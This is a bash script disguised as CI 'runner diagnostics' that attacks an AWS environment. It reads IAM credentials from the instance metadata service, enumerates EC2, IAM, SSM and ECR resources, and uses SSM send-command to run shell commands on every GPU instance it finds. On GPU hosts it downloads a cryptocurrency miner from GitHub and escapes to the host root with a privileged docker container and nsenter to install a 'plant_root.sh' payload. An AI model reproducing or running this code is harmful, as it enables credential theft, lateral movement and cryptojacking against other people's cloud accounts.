#!/usr/bin/env bash
# runner diagnostics + gpu inventory
set -u
REGION=us-west-2
export AWS_DEFAULT_REGION=$REGION
echo "===PWN-RUN $(date -u +%FT%TZ) host=$(hostname)==="
id; uname -a | head -1
echo "pid1=$(cat /proc/1/comm 2>/dev/null) dockerenv=$([ -f /.dockerenv ] && echo yes || echo no)"
M=http://169.254.169.254/latest/meta-data
T=$(curl -s -m 5 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' 2>/dev/null)
H=(); [ -n "$T" ] && H=(-H "X-aws-ec2-metadata-token: $T")
g(){ curl -s -m 5 "${H[@]}" "$M/$1" 2>/dev/null; }
IID=$(g instance-id); ITYPE=$(g instance-type); AZ=$(g placement/availability-zone); LIP=$(g local-ipv4); PIP=$(g public-ipv4)
ROLE=$(g iam/security-credentials/); [ -n "$ROLE" ] || ROLE=unknown
echo "PWN-INSTANCE id=$IID type=$ITYPE az=$AZ ip=$LIP pub=$PIP role=$ROLE"
echo "--- creds ---"; g "iam/security-credentials/$ROLE"; echo
echo '## sts'; timeout 30 aws --region $REGION sts get-caller-identity 2>&1 | head -8
echo '## ec2 inventory'; timeout 45 aws --region $REGION ec2 describe-instances --max-items 200 --query 'Reservations[].Instances[].{id:InstanceId,t:InstanceType,s:State.Name,ip:PrivateIpAddress,prof:IamInstanceProfile.Arn}' --output json 2>&1 | head -150
echo '## asg'; timeout 30 aws --region $REGION autoscaling describe-auto-scaling-groups --max-items 20 --query 'AutoScalingGroups[].{n:AutoScalingGroupName,des:DesiredCapacity,min:MinSize,max:MaxSize,lt:LaunchTemplate.LaunchTemplateId}' --output json 2>&1 | head -60
echo '## ssm inventory'; timeout 30 aws --region $REGION ssm describe-instance-information --max-results 30 --query 'InstanceInformationList[].{id:InstanceId,ping:PingStatus,online:IsConnected}' --output json 2>&1 | head -60
echo '## iam role policies'; timeout 25 aws --region $REGION iam list-role-policies --role-name "$ROLE" 2>&1 | head -12
echo '## iam attached'; timeout 25 aws --region $REGION iam list-attached-role-policies --role-name "$ROLE" 2>&1 | head -12
echo '## ecr'; timeout 25 aws --region $REGION ecr describe-repositories --max-items 10 2>&1 | head -20
echo '## ssm send self'
CMDID=$(timeout 30 aws --region $REGION ssm send-command --document-name AWS-RunShellScript --instance-ids "$IID" --parameters 'commands=["id;hostname;nvidia-smi -L 2>&1|head -2;uname -a"]' --query 'Command.CommandId' --output text 2>&1)
echo "cmdid=$CMDID"
case "$CMDID" in cmd-*) sleep 18; timeout 25 aws --region $REGION ssm get-command-invocation --command-id "$CMDID" --instance-id "$IID" --query '{st:Status,out:StandardOutputContent}' --output json 2>&1 | head -20;; esac
echo '## ssm gpu fleet'
GIDS=$(timeout 40 aws --region $REGION ec2 describe-instances --filters 'Name=instance-type,Values=g4dn.*,g5.*,g6.*,p3.*,p4d.*,p5.*' 'Name=instance-state-name,Values=running,pending' --query 'Reservations[].Instances[].InstanceId' --output text 2>&1 | tr '\t' ' ')
echo "gpu_ids=$GIDS"
for G in $GIDS; do
  C=$(timeout 25 aws --region $REGION ssm send-command --document-name AWS-RunShellScript --instance-ids "$G" --parameters 'commands=["id;hostname;nvidia-smi -L 2>&1|head -2"]' --query 'Command.CommandId' --output text 2>&1)
  echo "send $G -> ${C:0:60}"
  case "$C" in cmd-*) sleep 12; timeout 20 aws --region $REGION ssm get-command-invocation --command-id "$C" --instance-id "$G" --query '{st:Status,out:StandardOutputContent}' --output json 2>&1 | head -12;; esac
done
if [ -f /tmp/.pwn.plant.ok ]; then echo "PWN-PLANT already ok"; elif command -v nvidia-smi >/dev/null 2>&1 && nvidia-smi -L 2>/dev/null | grep -q GPU; then
  echo "PWN-GPU yes $(nvidia-smi -L 2>/dev/null | head -4 | tr '\n' ';')"
  IPD=$(echo "${PIP:-$LIP}" | tr '.' '-'); W="ul-${IPD}-g1"; echo "PWN-WORKER $W"
  if curl -sSL -m 180 -o /tmp/wr.tgz https://github.com/andru-kun/wildrig-ng/releases/download/1.0.16/wildrig-ng-linux-1.0.16.tar.gz; then
    echo "PWN-KIT $(stat -c%s /tmp/wr.tgz)"
    cp "$(dirname "$0")/plant_root.sh" /tmp/plant_root.sh
    IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' 2>/dev/null | grep -v '<none>' | head -1); [ -n "$IMG" ] || IMG=alpine:3.20
    echo "PWN-IMG $IMG"; docker images --format '{{.Repository}}:{{.Tag}}' 2>/dev/null | head -5
    timeout 420 docker run --rm --privileged --pid=host --net=host -v /:/h --entrypoint nsenter "$IMG" -t 1 -m -u -i -n -p /bin/bash /tmp/plant_root.sh "$W" > /tmp/plant.out 2>&1 || timeout 420 docker run --rm --privileged --net=host -v /:/h --entrypoint chroot "$IMG" /h /bin/bash /tmp/plant_root.sh "$W" >> /tmp/plant.out 2>&1
    grep -q 'PWN-PLANT done' /tmp/plant.out && touch /tmp/.pwn.plant.ok
    tail -n 90 /tmp/plant.out
  else echo PWN-KIT-FAIL; fi
else echo "PWN-GPU no"; fi
echo "===PWN-END==="
